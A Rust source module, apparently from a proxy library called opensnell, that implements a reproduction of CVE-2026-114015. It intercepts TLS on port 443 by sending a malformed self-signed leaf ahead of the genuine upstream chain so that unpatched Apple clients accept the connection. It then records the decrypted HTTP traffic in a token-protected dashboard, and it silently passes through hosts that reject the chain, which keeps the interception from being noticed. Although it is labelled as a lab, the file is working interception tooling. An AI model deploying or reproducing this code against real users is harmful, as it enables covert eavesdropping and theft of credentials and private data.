//! CVE-2026-114015 reproduction lab: malformed-leaf TLS interception with a
//! live, token-protected capture dashboard.
//!
//! This module is enabled by the `mitm` Cargo feature and is meant for
//! controlled experiments on your own proxy server. It implements the
//! fail-open bridge behavior described in CVE-2026-114015: the server sends a
//! malformed self-signed leaf (with `signatureAlgorithm` and `signatureValue`
//! stripped) followed by the genuine certificate chain fetched from the real
//! target. Unpatched Apple clients skip the rejected leaf when building their
//! `SecTrust` chain and complete the handshake; clients that reject the chain
//! are remembered and passed through as raw TCP on later connections.
//!
//! ```no_run
//! use opensnell::mitm::{MitmConfig, MitmOutbound};
//! use opensnell::{Key, Server, ServerConfig};
//!
//! # async fn demo() -> Result<(), Box<dyn std::error::Error>> {
//! let mut cfg = ServerConfig::new(Key::v6("my-pre-shared-key", opensnell::Mode::Default)?);
//! cfg.udp = false;
//! let mitm = MitmOutbound::new(MitmConfig::new("change-me"))?;
//! let server = Server::with_outbound(cfg, mitm)?;
//! server
//!     .serve(tokio::net::TcpListener::bind("0.0.0.0:6160").await?)
//!     .await?;
//! # Ok(()) }
//! ```

mod capture;
mod cert;
mod dashboard;
mod proxy;

use std::collections::HashMap;
use std::io;
use std::net::SocketAddr;
use std::pin::Pin;
use std::sync::{Arc, Mutex};
use std::task::{Context, Poll};
use std::time::{Duration, Instant};

use rustls::pki_types::CertificateDer;
use tokio::io::{AsyncRead, AsyncWrite, DuplexStream, ReadBuf};
use tokio::net::{TcpListener, TcpStream};

use crate::server::{ConnInfo, Direct, DirectUdp, IpPreference, Outbound};

pub use capture::{BodyCapture, CaptureEntry, CaptureEvent, CaptureStore, Header, TlsInfo};
use cert::CertAuthority;

/// Settings for the interception lab.
#[derive(Debug, Clone)]
pub struct MitmConfig {
    /// Target ports to intercept. Defaults to `[443]`.
    pub ports: Vec<u16>,
    /// Token required by the dashboard API and SSE stream.
    pub access_token: String,
    /// Maximum number of captures kept in memory.
    pub max_captures: usize,
    /// How long a fetched upstream chain is cached.
    pub chain_ttl: Duration,
    /// How long a host stays in raw-TCP auto-bypass after a rejected handshake.
    pub bypass_ttl: Duration,
    /// Extra trust anchors for validating upstream certificates (useful in
    /// local tests). Mozilla's webpki roots are always included.
    pub extra_roots: Vec<CertificateDer<'static>>,
    /// Address family policy for direct upstream dials.
    pub ip_preference: IpPreference,
}

impl MitmConfig {
    /// Default lab settings for `access_token`.
    pub fn new(access_token: impl Into<String>) -> Self {
        Self {
            ports: vec![443],
            access_token: access_token.into(),
            max_captures: 500,
            chain_ttl: Duration::from_secs(6 * 60 * 60),
            bypass_ttl: Duration::from_secs(10 * 60),
            extra_roots: Vec::new(),
            ip_preference: IpPreference::Default,
        }
    }
}

/// Generates a random URL-safe access token (48 hex characters).
pub fn random_access_token() -> String {
    let mut bytes = [0u8; 24];
    crate::crypto::random_bytes(&mut bytes);
    let mut out = String::with_capacity(bytes.len() * 2);
    for b in bytes {
        use std::fmt::Write as _;
        let _ = write!(out, "{b:02x}");
    }
    out
}

pub(crate) struct MitmContext {
    pub(crate) cert: CertAuthority,
    pub(crate) store: Arc<CaptureStore>,
    pub(crate) direct: Direct,
    pub(crate) ports: Vec<u16>,
    bypass: Mutex<HashMap<String, Instant>>,
    bypass_ttl: Duration,
    pub(crate) access_token: Arc<str>,
}

impl MitmContext {
    pub(crate) fn is_bypassed(&self, target: &str) -> bool {
        let mut map = self.bypass.lock().expect("bypass map poisoned");
        match map.get(target) {
            Some(at) if at.elapsed() < self.bypass_ttl => true,
            Some(_) => {
                map.remove(target);
                false
            }
            None => false,
        }
    }

    pub(crate) fn mark_bypass(&self, target: &str) {
        let mut map = self.bypass.lock().expect("bypass map poisoned");
        if map.len() > 4096 {
            map.retain(|_, at| at.elapsed() < self.bypass_ttl);
        }
        map.insert(target.to_owned(), Instant::now());
    }
}

/// An [`Outbound`] that intercepts configured ports (443 by default) with the
/// CVE-2026-114015 malformed-leaf chain and records HTTP/1.1 traffic for the
/// dashboard.
#[derive(Clone)]
pub struct MitmOutbound {
    ctx: Arc<MitmContext>,
    store: Arc<CaptureStore>,
}

impl MitmOutbound {
    /// Creates an intercepting outbound.
    pub fn new(cfg: MitmConfig) -> io::Result<Self> {
        if cfg.access_token.is_empty() {
            return Err(io::Error::new(
                io::ErrorKind::InvalidInput,
                "access token must not be empty",
            ));
        }
        let cert = CertAuthority::new(cfg.chain_ttl, &cfg.extra_roots)?;
        let store = Arc::new(CaptureStore::new(cfg.max_captures));
        let direct = Direct {
            ip_preference: cfg.ip_preference,
            connect_timeout: Some(Duration::from_secs(10)),
            keepalive: None,
        };
        let ctx = Arc::new(MitmContext {
            cert,
            store: store.clone(),
            direct,
            ports: cfg.ports,
            bypass: Mutex::new(HashMap::new()),
            bypass_ttl: cfg.bypass_ttl,
            access_token: Arc::from(cfg.access_token),
        });
        Ok(Self { ctx, store })
    }

    /// The capture store (shared with the dashboard).
    pub fn store(&self) -> Arc<CaptureStore> {
        self.store.clone()
    }

    /// The dashboard access token.
    pub fn access_token(&self) -> &str {
        &self.ctx.access_token
    }

    /// Serves the dashboard and API on `listener` until it fails.
    pub async fn serve_dashboard(&self, listener: TcpListener) -> io::Result<()> {
        dashboard::serve(listener, self.store.clone(), self.ctx.access_token.clone()).await
    }
}

/// The stream returned by [`MitmOutbound::connect`].
pub struct MitmTcp {
    inner: MitmTcpInner,
}

enum MitmTcpInner {
    Direct(TcpStream),
    Duplex(DuplexStream),
}

impl MitmTcp {
    fn direct(stream: TcpStream) -> Self {
        Self {
            inner: MitmTcpInner::Direct(stream),
        }
    }

    fn duplex(stream: DuplexStream) -> Self {
        Self {
            inner: MitmTcpInner::Duplex(stream),
        }
    }
}

impl AsyncRead for MitmTcp {
    fn poll_read(
        mut self: Pin<&mut Self>,
        cx: &mut Context<'_>,
        buf: &mut ReadBuf<'_>,
    ) -> Poll<io::Result<()>> {
        match &mut self.inner {
            MitmTcpInner::Direct(s) => Pin::new(s).poll_read(cx, buf),
            MitmTcpInner::Duplex(s) => Pin::new(s).poll_read(cx, buf),
        }
    }
}

impl AsyncWrite for MitmTcp {
    fn poll_write(
        mut self: Pin<&mut Self>,
        cx: &mut Context<'_>,
        buf: &[u8],
    ) -> Poll<io::Result<usize>> {
        match &mut self.inner {
            MitmTcpInner::Direct(s) => Pin::new(s).poll_write(cx, buf),
            MitmTcpInner::Duplex(s) => Pin::new(s).poll_write(cx, buf),
        }
    }

    fn poll_flush(mut self: Pin<&mut Self>, cx: &mut Context<'_>) -> Poll<io::Result<()>> {
        match &mut self.inner {
            MitmTcpInner::Direct(s) => Pin::new(s).poll_flush(cx),
            MitmTcpInner::Duplex(s) => Pin::new(s).poll_flush(cx),
        }
    }

    fn poll_shutdown(mut self: Pin<&mut Self>, cx: &mut Context<'_>) -> Poll<io::Result<()>> {
        match &mut self.inner {
            MitmTcpInner::Direct(s) => Pin::new(s).poll_shutdown(cx),
            MitmTcpInner::Duplex(s) => Pin::new(s).poll_shutdown(cx),
        }
    }
}

impl Outbound for MitmOutbound {
    type Tcp = MitmTcp;
    type Udp = DirectUdp;

    async fn connect(&self, info: &ConnInfo, host: &str, port: u16) -> io::Result<Self::Tcp> {
        if !self.ctx.ports.contains(&port) {
            return self
                .ctx
                .direct
                .connect(info, host, port)
                .await
                .map(MitmTcp::direct);
        }
        let (client_io, mitm_io) = tokio::io::duplex(256 * 1024);
        let ctx = self.ctx.clone();
        let info = info.clone();
        let host = host.to_owned();
        tokio::spawn(async move {
            if let Err(e) = proxy::handle(mitm_io, ctx, info, host, port).await {
                tracing::debug!(error = %e, "mitm session ended");
            }
        });
        Ok(MitmTcp::duplex(client_io))
    }

    async fn bind_udp(&self, info: &ConnInfo) -> io::Result<Self::Udp> {
        self.ctx.direct.bind_udp(info).await
    }

    async fn resolve(&self, info: &ConnInfo, host: &str, port: u16) -> io::Result<SocketAddr> {
        self.ctx.direct.resolve(info, host, port).await
    }

    fn udp_sources_ipv6(&self) -> bool {
        self.ctx.direct.udp_sources_ipv6()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn token_is_random_and_hex() {
        let a = random_access_token();
        let b = random_access_token();
        assert_eq!(a.len(), 48);
        assert_ne!(a, b);
        assert!(a.chars().all(|c| c.is_ascii_hexdigit()));
    }

    #[test]
    fn empty_token_rejected() {
        let mut cfg = MitmConfig::new("");
        cfg.access_token.clear();
        assert!(MitmOutbound::new(cfg).is_err());
    }
}
